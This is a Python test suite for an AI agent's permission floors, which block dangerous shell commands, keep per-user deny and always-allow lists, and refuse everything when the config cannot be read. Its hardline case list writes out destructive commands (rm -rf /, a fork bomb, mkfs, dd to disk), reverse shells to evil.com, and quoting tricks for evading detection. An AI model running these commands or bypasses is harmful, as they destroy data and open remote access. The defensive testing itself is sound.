# -*- coding: utf-8 -*-
"""审批底线 floors 测试 — 借鉴 Hermes approval/floors.py（borrow-list #4）

覆盖：硬线拦截（含引号/转义/ANSI-C 变体绕过尝试）、用户 deny glob、
永不允许/总是允许清单（按用户级持久化）、配置读不出宁可全拦、
PermissionGate 接线（floors 先于引擎/缓存/弹窗）。
"""

import asyncio
import json
import os

import pytest

from agent import permission_floors as floors
from agent.permission_floors import (
    entry_key,
    evaluate,
    hardline_match,
    normalize_variants,
    record_always_allow,
    record_never_allow,
    snapshot,
    PolicyUnverified,
)
from agent.permission_gate import PermissionGate


def run(coro):
    return asyncio.run(coro)


@pytest.fixture(autouse=True)
def _floors_isolated(tmp_path, monkeypatch):
    """floors 清单隔离到临时目录（禁读写真实 data/permission_floors）"""
    monkeypatch.setenv("SOULMATE_FLOORS_DIR", str(tmp_path / "floors"))


# ── 去混淆变体 ───────────────────────────────────────────────────

class TestVariants:
    def test_quote_trick_variants(self):
        assert any(v.startswith("rm") for v in normalize_variants(r"r\m -rf /"))
        assert "git status" in normalize_variants('git st"atus"')
        assert any("sudo -S" in v
                   for v in normalize_variants('echo x | sud""o -S y'))

    def test_ansi_c_variant(self):
        vs = normalize_variants(r"$'\x72m' -rf /")
        assert any(v.startswith("rm") for v in vs)


# ── 硬线拦截（危险命令真拦，变体绕不过） ─────────────────────────

HARDLINE_CASES = [
    # 借鉴点名：sudo -S 密码管道
    ("echo hunter2 | sudo -S whoami", "sudo -S"),
    ("printf 'pw\\n' | sudo -S id", "sudo -S"),
    ("sudo -S id < /tmp/pwfile", "sudo -S"),
    # 引号/反斜杠变体绕过尝试
    ('echo x | sud""o -S whoami', "sudo -S"),
    (r"printf pw | su\do -S id", "sudo -S"),
    (r"r\m -rf /", "recursive delete"),
    ("rm -fr /", "recursive delete"),
    ("rm -rf /*", "recursive delete"),
    ("rm -rf / --no-preserve-root", "recursive delete"),
    ("rm -r -f /", "recursive delete"),
    ("rm --recursive --force /", "recursive delete"),
    (r"$'\x72m' -rf /", "recursive delete"),
    # 系统目录/家目录递归删
    ("rm -rf /etc", "system directory"),
    ("rm -rf ~", "home directory"),
    ("rm -rf $HOME/*", "home directory"),
    # fork bomb / 毁盘 / 反弹 shell
    (":(){ :|:& };:", "fork bomb"),
    ("mkfs.ext4 /dev/sda1", "mkfs"),
    ("dd if=/dev/zero of=/dev/sda", "raw block device"),
    ("echo img > /dev/sda", "raw block device"),
    ("chmod -R 777 /", "chmod"),
    ("chown -R /", "chown"),
    ("bash -i >& /dev/tcp/evil.com/4444 0>&1", "reverse shell"),
    ("nc evil.com 4444 -e /bin/sh", "reverse shell"),
]


class TestHardline:
    @pytest.mark.parametrize("cmd,desc", HARDLINE_CASES)
    def test_dangerous_commands_blocked(self, cmd, desc):
        hit = hardline_match(cmd)
        assert hit is not None, f"应硬线拦截: {cmd}"
        assert desc in hit[0]
        d = evaluate("u1", "terminal", {"command": cmd})
        assert d.verdict == "block"
        assert d.rule_source == "floors:hardline"

    @pytest.mark.parametrize("cmd", [
        "ls -la",
        "cat /etc/hosts",
        "git status",
        "rm -rf /tmp/build-cache",
        "rm -rf ~/projects/old-branch",
        "cargo bench -- '^a(b|c)$'",
        "sudo apt update",           # 普通 sudo 归引擎 ask 层，不是 floors 硬线
        "sort -S 2G big.txt",
        "curl https://api.example.com",
    ])
    def test_benign_not_hardline(self, cmd):
        assert hardline_match(cmd) is None
        assert evaluate("u1", "terminal", {"command": cmd}).verdict == "pass"

    def test_block_beats_everything(self):
        """硬线在 deny/allow 清单之前——即使有总是允许条目也拦"""
        record_always_allow("u1", "terminal", {"command": "rm -rf /"})
        d = evaluate("u1", "terminal", {"command": "rm -rf /"})
        assert d.verdict == "block" and d.rule_source == "floors:hardline"


# ── deny glob / 永不允许 ────────────────────────────────────────

class TestDenyGlobs:
    def test_manual_deny_glob_matches(self):
        path = floors._store_path("u1")
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps({"version": 1, "deny": ["git push*"]}),
                        encoding="utf-8")
        d = evaluate("u1", "terminal", {"command": "git push origin main"})
        assert d.verdict == "block" and d.rule_source == "floors:user-deny"
        assert d.rule_content == "git push*"

    def test_deny_glob_matches_deobfuscated_variant(self):
        """deny glob 对去混淆变体匹配——git st"atus" 绕不过 git status*"""
        path = floors._store_path("u1")
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps({"version": 1, "deny": ["git status*"]}),
                        encoding="utf-8")
        for cmd in ("git status", 'git st"atus"', r"git st\atus"):
            d = evaluate("u1", "terminal", {"command": cmd})
            assert d.verdict == "block", f"变体绕过: {cmd}"

    def test_never_allow_persisted_and_blocks(self):
        key = record_never_allow("u1", "terminal",
                                 {"command": "git push origin main"})
        assert key == "git push origin main"
        snap = snapshot("u1")
        assert any(e["pattern"] == key for e in snap["deny"])
        # 直接拒 + 变体同样拒
        for cmd in ("git push origin main", 'git p""ush origin main'):
            d = evaluate("u1", "terminal", {"command": cmd})
            assert d.verdict == "block"
            assert d.rule_source == "floors:user-deny"

    def test_never_allow_call_entry_for_non_command_tool(self):
        args = {"path": "/etc/passwd"}
        key = record_never_allow("u1", "read_file", args)
        assert key.startswith("call:")
        assert evaluate("u1", "read_file", args).verdict == "block"
        # 不同参数不受牵连
        assert evaluate("u1", "read_file", {"path": "/tmp/a"}).verdict == "pass"

    def test_deny_beats_always_allow(self):
        args = {"command": "npm publish"}
        record_always_allow("u1", "terminal", args)
        record_never_allow("u1", "terminal", args)  # 同键=最新决定优先
        assert evaluate("u1", "terminal", args).verdict == "block"


# ── 总是允许（一次允许永不再问） ─────────────────────────────────

class TestAlwaysAllow:
    def test_always_allow_bypasses(self):
        args = {"command": "systemctl status opensoul"}
        key = record_always_allow("u1", "terminal", args)
        assert key == "systemctl status opensoul"
        d = evaluate("u1", "terminal", args)
        assert d.verdict == "bypass"
        assert d.rule_source == "floors:always-allow"

    def test_always_allow_not_applied_to_other_commands(self):
        record_always_allow("u1", "terminal", {"command": "git fetch"})
        assert evaluate("u1", "terminal",
                        {"command": "git push"}).verdict == "pass"

    def test_compound_command_gets_no_allowlist_shortcut(self):
        """复合命令（未加引号 ;|&<>）不享允许清单捷径——git status && ... 不放行"""
        record_always_allow("u1", "terminal", {"command": "git status"})
        d = evaluate("u1", "terminal",
                     {"command": "git status && echo done"})
        assert d.verdict == "pass"

    def test_quoted_metachars_are_literal(self):
        """引号内元字符是字面参数，不把命令判成复合（Hermes 同语义）"""
        record_always_allow("u1", "terminal",
                            {"command": "cargo bench -- '^a(b|c)$'"})
        d = evaluate("u1", "terminal",
                     {"command": "cargo bench -- '^a(b|c)$'"})
        assert d.verdict == "bypass"

    def test_glob_metachar_escaped_in_auto_entries(self):
        """自动条目转义 glob 元字符=精确匹配，不通配到别的命令"""
        record_always_allow("u1", "terminal", {"command": "git log *"})
        assert evaluate("u1", "terminal",
                        {"command": "git log *"}).verdict == "bypass"
        assert evaluate("u1", "terminal",
                        {"command": "git log --all"}).verdict == "pass"

    def test_always_allow_allows_call_entry(self):
        args = {"path": "/tmp/x", "content": "hi"}
        key = record_always_allow("u1", "write_file", args)
        assert key.startswith("call:")
        assert evaluate("u1", "write_file", args).verdict == "bypass"

    def test_always_allow_overrides_never_allow_same_key(self):
        args = {"command": "docker ps"}
        record_never_allow("u1", "terminal", args)
        record_always_allow("u1", "terminal", args)  # 最新决定=允许
        d = evaluate("u1", "terminal", args)
        assert d.verdict == "bypass"
        assert not any(e["pattern"] == "docker ps"
                       for e in snapshot("u1")["deny"])


# ── 安全默认：配置读不出宁可全拦 ─────────────────────────────────

class TestFailClosed:
    def test_corrupt_store_blocks_everything(self):
        path = floors._store_path("u1")
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text("{not json", encoding="utf-8")
        for tool, args in (("read_file", {"path": "a.py"}),
                           ("terminal", {"command": "ls"}),
                           ("todo", {})):
            d = evaluate("u1", tool, args)
            assert d.verdict == "block", f"{tool} 配置读不出必须全拦"
            assert d.rule_source == "floors:policy-unverified"

    def test_malformed_deny_field_blocks_everything(self):
        path = floors._store_path("u1")
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps({"deny": "not-a-list"}), encoding="utf-8")
        assert evaluate("u1", "terminal", {"command": "ls"}).verdict == "block"

    def test_unreadable_store_blocks_everything(self):
        path = floors._store_path("u1")
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text("{}", encoding="utf-8")
        os.chmod(path, 0o000)
        try:
            d = evaluate("u1", "terminal", {"command": "ls"})
            assert d.verdict == "block"
            assert d.rule_source == "floors:policy-unverified"
        finally:
            os.chmod(path, 0o644)

    def test_missing_store_is_empty_rules_not_block(self):
        assert evaluate("u-none", "terminal", {"command": "ls"}).verdict == "pass"


# ── 按用户级持久化 ───────────────────────────────────────────────

class TestPerUser:
    def test_user_isolation(self):
        record_never_allow("user-a", "terminal", {"command": "git push"})
        assert evaluate("user-a", "terminal",
                        {"command": "git push"}).verdict == "block"
        assert evaluate("user-b", "terminal",
                        {"command": "git push"}).verdict == "pass"

    def test_persistence_across_reload(self):
        record_always_allow("user-a", "terminal", {"command": "make build"})
        snap = snapshot("user-a")           # 重新从磁盘读
        assert any(e["pattern"] == "make build"
                   for e in snap["always_allow"])
        assert evaluate("user-a", "terminal",
                        {"command": "make build"}).verdict == "bypass"

    def test_hostile_user_id_no_path_traversal(self):
        key = record_never_allow("../../etc", "terminal", {"command": "x"})
        p = floors._store_path("../../etc")
        assert p.parent == floors._store_dir()
        assert snapshot("../../etc")["deny"][0]["pattern"] == key

    def test_hand_edited_string_entries_accepted(self):
        path = floors._store_path("u1")
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps({"deny": ["docker rm *"],
                                    "always_allow": ["jq *"]}),
                        encoding="utf-8")
        assert evaluate("u1", "terminal",
                        {"command": "docker rm abc"}).verdict == "block"
        assert evaluate("u1", "terminal",
                        {"command": "jq .data"}).verdict == "bypass"


# ── 条目键 ───────────────────────────────────────────────────────

class TestEntryKey:
    def test_command_tool_key_is_command_text(self):
        assert entry_key("terminal", {"command": "ls  -la"}) == "ls -la"

    def test_non_command_tool_key_is_call_signature(self):
        k = entry_key("read_file", {"path": "a"})
        assert k.startswith("call:") and len(k) == 5 + 24

    def test_whitespace_normalization(self):
        assert (entry_key("terminal", {"command": "git   status"})
                == entry_key("terminal", {"command": "git status"}))


# ── PermissionGate 接线（floors 先于引擎/缓存/弹窗） ─────────────

class FakeEngine:
    def __init__(self, decision=None, raise_exc=None):
        self.decision = decision or {"behavior": "allow"}
        self.raise_exc = raise_exc
        self.calls = []
        self.outcomes = []

    async def _call_engine(self, tool_name, tool_args, session_id, working_dir):
        self.calls.append((tool_name, tool_args))
        if self.raise_exc:
            raise self.raise_exc
        return self.decision

    async def _record_outcome(self, decision_id, outcome, comment=""):
        self.outcomes.append((decision_id, outcome, comment))


ASK_DECISION = {
    "behavior": "ask", "decision_id": "ask-fl", "decision_reason": "high risk",
    "rule_source": "", "rule_content": "", "mode": "default", "risk": "high",
    "suggested_rules": [],
}


def make_gate(decision=None, raise_exc=None, **kw):
    gate = PermissionGate(**kw)
    fake = FakeEngine(decision=decision, raise_exc=raise_exc)
    gate._call_engine = fake._call_engine
    gate._record_outcome = fake._record_outcome
    return gate, fake


class TestGateFloorsWiring:
    def test_hardline_blocks_before_engine_and_prompt(self):
        """危险命令真拦：引擎不咨询、弹窗不发起"""
        gate, fake = make_gate({"behavior": "allow"})
        prompt_calls = []

        async def approve(tool_name, tool_args, decision):
            prompt_calls.append(tool_name)
            return True

        r = run(gate.check("s1", "terminal",
                           {"command": "echo pw | sudo -S id"},
                           request_approval=approve))
        assert r.allowed is False and r.behavior == "floors-deny"
        assert r.denial_class == "floors:hardline"
        assert "[PERMISSION DENIED - FLOORS]" in r.blocked_reason
        assert fake.calls == [] and prompt_calls == []

    def test_never_allow_direct_reject_no_prompt(self):
        """永不允许后直接拒：同命令（含引号变体）不弹窗不放行"""
        record_never_allow("u1", "terminal", {"command": "git push origin main"})
        gate, fake = make_gate({"behavior": "allow"})
        prompt_calls = []

        async def approve(tool_name, tool_args, decision):
            prompt_calls.append(tool_name)
            return True

        for cmd in ("git push origin main", 'git p""ush origin main'):
            r = run(gate.check("s1", "terminal", {"command": cmd},
                               request_approval=approve, user_id="u1"))
            assert r.allowed is False and r.behavior == "floors-deny"
        assert prompt_calls == []

    def test_always_allow_zero_prompt_pass(self):
        """总是允许后同命令零打扰放行：引擎 ask 被直转放行，弹窗零发起"""
        record_always_allow("u1", "terminal",
                            {"command": "systemctl status opensoul"})
        gate, fake = make_gate(dict(ASK_DECISION))
        prompt_calls = []

        async def approve(tool_name, tool_args, decision):
            prompt_calls.append(tool_name)
            return True

        r = run(gate.check("s1", "terminal",
                           {"command": "systemctl status opensoul"},
                           request_approval=approve, user_id="u1"))
        assert r.allowed is True and r.behavior == "floors-allow"
        assert r.human_approved is True
        assert r.rule_source == "floors:always-allow"
        assert prompt_calls == []            # 零打扰
        assert fake.calls and fake.calls[0][0] == "terminal"  # 引擎仍过（deny 胜出面）
        assert fake.outcomes == [("ask-fl", "approved",
                                  "floors permanent allowlist (ask bypassed, no prompt)")]

    def test_always_allow_does_not_override_engine_deny(self):
        record_always_allow("u1", "terminal", {"command": "deploy prod"})
        gate, fake = make_gate({"behavior": "deny", "decision_reason": "no",
                                "decision_id": "d1", "rule_source": "builtin",
                                "rule_content": "deploy *", "mode": "default",
                                "suggested_rules": []})
        r = run(gate.check("s1", "terminal", {"command": "deploy prod"},
                           user_id="u1"))
        assert r.allowed is False and r.behavior == "deny"

    def test_floors_block_beats_session_cache(self):
        """永不允许落清单后，会话缓存里的旧批准也拦（floors 先于缓存）"""
        gate, fake = make_gate(dict(ASK_DECISION))

        async def approve(tool_name, tool_args, decision):
            return True

        args = {"command": "python deploy.py"}
        r1 = run(gate.check("s1", "terminal", args, request_approval=approve))
        assert r1.allowed is True
        record_never_allow("u1", "terminal", args)
        r2 = run(gate.check("s1", "terminal", args,
                            request_approval=approve, user_id="u1"))
        assert r2.allowed is False and r2.behavior == "floors-deny"

    def test_normal_command_unaffected(self):
        """普通命令不受影响：引擎 allow 直通、ask 仍照常弹一次"""
        gate, fake = make_gate({"behavior": "allow"})
        r = run(gate.check("s1", "terminal", {"command": "ls -la"}))
        assert r.allowed is True and r.behavior == "allow"

        gate2, fake2 = make_gate(dict(ASK_DECISION))
        prompt_calls = []

        async def approve(tool_name, tool_args, decision):
            prompt_calls.append(tool_name)
            return True

        r2 = run(gate2.check("s1", "terminal", {"command": "python deploy.py"},
                             request_approval=approve))
        assert r2.allowed is True and r2.behavior == "ask-approved"
        assert prompt_calls == ["terminal"]

    def test_user_id_scoped_allowlist(self):
        record_always_allow("user-a", "terminal", {"command": "make build"})
        gate, fake = make_gate(dict(ASK_DECISION))
        prompt_calls = []

        async def approve(tool_name, tool_args, decision):
            prompt_calls.append(tool_name)
            return True

        # 两个用户各自会话（同会话审批缓存会盖过允许清单差异，隔离要分开会话看）
        r = run(gate.check("s-b", "terminal", {"command": "make build"},
                           request_approval=approve, user_id="user-b"))
        assert prompt_calls == ["terminal"]      # user-b 未获授权，照常问
        r2 = run(gate.check("s-a", "terminal", {"command": "make build"},
                            request_approval=approve, user_id="user-a"))
        assert r2.behavior == "floors-allow"     # user-a 零打扰
        assert prompt_calls == ["terminal"]

    def test_policy_unverified_blocks_all_tools(self):
        path = floors._store_path("u1")
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text("broken{", encoding="utf-8")
        gate, fake = make_gate({"behavior": "allow"})
        r = run(gate.check("s1", "read_file", {"path": "a.py"}, user_id="u1"))
        assert r.allowed is False and r.behavior == "floors-deny"
        assert r.denial_class == "floors:policy-unverified"
        assert fake.calls == []


# ── 弹窗四档回包 → 落清单（真方法 × 假传输，test_cross_agent_recall_auth
#    同款轻量 harness：不构造完整 SoulMateAgent，直接驱动未绑定方法） ──────

class _FakeAcpClient:
    def __init__(self, response):
        self.response = response
        self.calls = []

    async def request_permission(self, options=None, session_id=None,
                                 tool_call=None):
        self.calls.append({"options": list(options or []), "session_id": session_id})
        return self.response


class _AgentStub:
    def __init__(self, response, uid="u-modal"):
        self._client = _FakeAcpClient(response)
        self._uid = uid

    def _session_owner_user_id(self, session_id):
        return self._uid


class TestModalOptionsRoundTrip:
    def _drive(self, response, tool_name="terminal",
               tool_args=None, uid="u-modal"):
        from agent.soulmate_agent import SoulMateAgent

        stub = _AgentStub(response, uid=uid)
        ok = run(SoulMateAgent._request_tool_approval(
            stub, "s-modal", tool_name, tool_args or {"command": "git fetch"},
            {"decision_id": "dec-1", "decision_reason": "risk", "risk": "high"}))
        return ok, stub

    def test_options_are_four_kinds(self):
        ok, stub = self._drive(
            {"outcome": {"outcome": "selected", "optionId": "allow_once"}})
        assert ok is True
        opts = stub._client.calls[0]["options"]
        assert [(o.option_id, o.kind) for o in opts] == [
            ("allow_once", "allow_once"),
            ("allow_always", "allow_always"),
            ("reject_once", "reject_once"),
            ("reject_always", "reject_always"),
        ]

    def test_allow_always_persists_allowlist(self):
        ok, stub = self._drive(
            {"outcome": {"outcome": "selected", "optionId": "allow_always"}})
        assert ok is True
        snap = snapshot("u-modal")
        assert any(e["pattern"] == "git fetch" for e in snap["always_allow"])
        assert evaluate("u-modal", "terminal",
                        {"command": "git fetch"}).verdict == "bypass"

    def test_reject_always_persists_deny(self):
        ok, stub = self._drive(
            {"outcome": {"outcome": "selected", "optionId": "reject_always"}})
        assert ok is False
        snap = snapshot("u-modal")
        assert any(e["pattern"] == "git fetch" for e in snap["deny"])
        assert evaluate("u-modal", "terminal",
                        {"command": "git fetch"}).verdict == "block"

    def test_allow_once_leaves_lists_untouched(self):
        ok, stub = self._drive(
            {"outcome": {"outcome": "selected", "optionId": "allow_once"}})
        assert ok is True
        snap = snapshot("u-modal")
        assert snap["deny"] == [] and snap["always_allow"] == []

    def test_cancelled_is_reject(self):
        ok, _ = self._drive({"outcome": {"outcome": "cancelled"}})
        assert ok is False

    def test_pydantic_model_response_also_parsed(self):
        """acp 库把 wire 回包解析成 RequestPermissionResponse 模型——同判"""
        from acp.schema import AllowedOutcome, RequestPermissionResponse

        resp = RequestPermissionResponse(
            outcome=AllowedOutcome(outcome="selected", optionId="reject_always"))
        ok, stub = self._drive(resp)
        assert ok is False
        assert any(e["pattern"] == "git fetch"
                   for e in snapshot("u-modal")["deny"])

    def test_floors_block_short_circuits_before_prompt(self):
        """提示漏斗内再过 floors：永不允许后连 ACP 请求都不发（直接拒）"""
        record_never_allow("u-modal", "terminal", {"command": "git fetch"})
        ok, stub = self._drive(None)   # response 不会被用到
        assert ok is False
        assert stub._client.calls == []

    def test_floors_allow_short_circuits_before_prompt(self):
        record_always_allow("u-modal", "terminal", {"command": "git fetch"})
        ok, stub = self._drive(None)
        assert ok is True
        assert stub._client.calls == []
